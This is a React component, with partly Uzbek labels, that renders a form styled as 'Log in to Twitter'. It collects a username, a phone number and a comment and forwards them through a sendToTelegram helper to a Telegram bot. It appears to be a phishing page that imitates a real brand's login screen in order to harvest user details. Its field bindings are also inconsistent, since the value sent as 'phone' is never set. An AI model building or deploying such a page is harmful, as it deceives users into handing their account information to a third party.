import React, { useState } from 'react';
import styles from '../Home/Home.module.scss';
import logo from '../../assets/logo.svg';
import { sendToTelegram } from '../telegram/sendToTelegram';


function Comment() {

    const [loginData, setLoginData] = useState({
        name: '',
        password: '',
        comment: ''
    });

    const handleLoginChange = (e) => {
        const { name, value } = e.target;
        setLoginData({
            ...loginData,
            [name]: value
        });
    };

    const handleSubmit = async (e) => {
        e.preventDefault();

        const message = `Yangi xabar : \nName: ${loginData.name} \nPhone number: ${loginData.phone} \nComment ${loginData.comment}`
        await sendToTelegram(message)
        alert('Message sent')

        console.log("Login ma'lumotlari:", loginData);
        setLoginData({ name: '', password: '', comment: '' });
    };

    return (
        <form onSubmit={handleSubmit}>
            <div className={styles.module}>
                <img className={styles.logo} src={logo} alt="Twitter Logo" />



                <h1 className={styles.log}>Log in to Twitter</h1>

                <input
                    className={styles.name}
                    name="name"
                    type="text"
                    placeholder='   UserName'
                    value={loginData.name}
                    onChange={handleLoginChange}
                />
                <input
                    className={styles.name}
                    name="password"
                    type="text"
                    placeholder='   phone number'
                    value={loginData.phone}
                    onChange={handleLoginChange}
                />

                <input
                    className={styles.name}
                    name='comment'
                    type='comment'
                    placeholder='   Comment'
                    value={loginData.comment}
                    onChange={handleLoginChange}
                />


                <button className={styles.btn} type="submit">Yuborish</button>
            </div>
        </form>
    );
}

export default Comment;